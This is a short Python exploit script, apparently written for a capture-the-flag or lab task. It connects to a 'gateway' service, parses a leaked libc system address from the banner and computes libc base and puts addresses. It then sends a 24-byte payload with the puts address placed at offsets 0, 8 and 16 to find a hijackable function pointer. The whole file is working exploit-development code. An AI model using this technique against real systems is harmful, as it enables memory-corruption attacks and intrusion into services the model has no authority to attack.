import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk:
            break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def test_puts_offset(offset):
    host, port = get_target()
    s = socket.socket()
    s.settimeout(2.0)
    s.connect((host, port))

    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    system_addr = int(m_sys.group(1), 16)
    libc_base = system_addr - 0x50d70
    puts_addr = libc_base + 0x80e50

    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'probe\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    payload = bytearray(24)
    payload[offset:offset+8] = p64(puts_addr)
    s.sendall(bytes(payload))

    try:
        res1 = recv_until(s, b'pipeline flushed.\n')
        # Check if another line comes after
        time.sleep(0.2)
        res2 = s.recv(4096)
        print(f"Offset {offset}: res1={repr(res1)}, res2={repr(res2)}")
    except Exception as e:
        print(f"Offset {offset}: exc={e}")
    s.close()

for off in [0, 8, 16]:
    test_puts_offset(off)
